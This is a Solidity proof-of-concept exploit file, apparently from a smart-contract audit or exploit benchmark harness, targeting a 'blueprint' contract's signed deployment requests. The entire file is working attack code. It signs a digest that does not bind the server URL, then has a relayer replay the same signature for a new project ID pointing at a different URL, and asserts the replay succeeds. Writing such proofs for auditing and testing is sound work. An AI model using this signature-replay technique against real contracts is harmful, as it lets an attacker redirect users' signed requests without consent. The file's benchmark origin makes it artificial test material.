// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes32 digest1 = blueprint.getRequestDeploymentDigest(pid1, proposal, url1);
        bytes32 digest2 = blueprint.getRequestDeploymentDigest(pid1, proposal, url2);

        // Vulnerability requires the digest to be identical when only serverURL differs.
        assertEq(digest1, digest2, "digest binds serverURL");

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest1);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid1, proposal, url1, sig);

        // Reuse the same signature with a different serverURL on a fresh projectId.
        vm.prank(relayer);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid2, proposal, url2, sig);

        assertEq(blueprint.getLatestUserProjectID(signer), pid2, "signature reused for different serverURL");
    }
}
